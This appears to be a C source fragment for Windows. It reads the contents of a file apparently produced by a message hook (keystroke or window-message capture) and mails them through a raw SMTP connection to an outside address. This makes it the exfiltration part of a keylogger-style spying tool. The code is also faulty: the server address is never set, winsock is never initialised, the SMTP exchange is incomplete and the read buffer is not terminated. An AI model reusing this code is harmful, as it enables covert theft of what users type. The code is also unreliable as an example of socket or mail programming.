#include <stdio.h>
#include <winsock2.h>
int SendMail(char *EmailServer, char *EmailTo, char *EmailFrom, char *EmailMsg);
int WndProcMail(void)
{
  FILE *fpResult = fopen("c:\\MsgHookResult.txt", "rb");
  char buf[1024];
  fread(buf, 1, 1000, fpResult);
  SendMail("gmail-smtp-in.l.google.com", "ysoftman@gmail.com", "ysoftman@naver.com", buf);
  return 1;
}
int SendMail(char *EmailServer, char *EmailTo, char *EmailFrom, char *EmailMsg)
{
  struct sockaddr_in dest_addr;
  dest_addr.sin_port = htons(25);
  SOCKET mySocket = socket(AF_INET, SOCK_STREAM, 0);
  connect(mySocket, (struct sockaddr*)&dest_addr, sizeof(dest_addr));
  char EmailBuf[4096];
  sprintf(EmailBuf, "MAIL FROM:<%s>\n", EmailFrom);
  send(mySocket, EmailBuf, strlen(EmailBuf), 0);
  sprintf(EmailBuf, "RCPT TO:<%s>\n", EmailTo);
  send(mySocket, EmailBuf, strlen(EmailBuf), 0);
  strcpy(EmailBuf, "DATA\n");
  send(mySocket, EmailBuf, strlen(EmailBuf), 0);
  send(mySocket, EmailMsg, strlen(EmailMsg), 0);
  return 1;
}
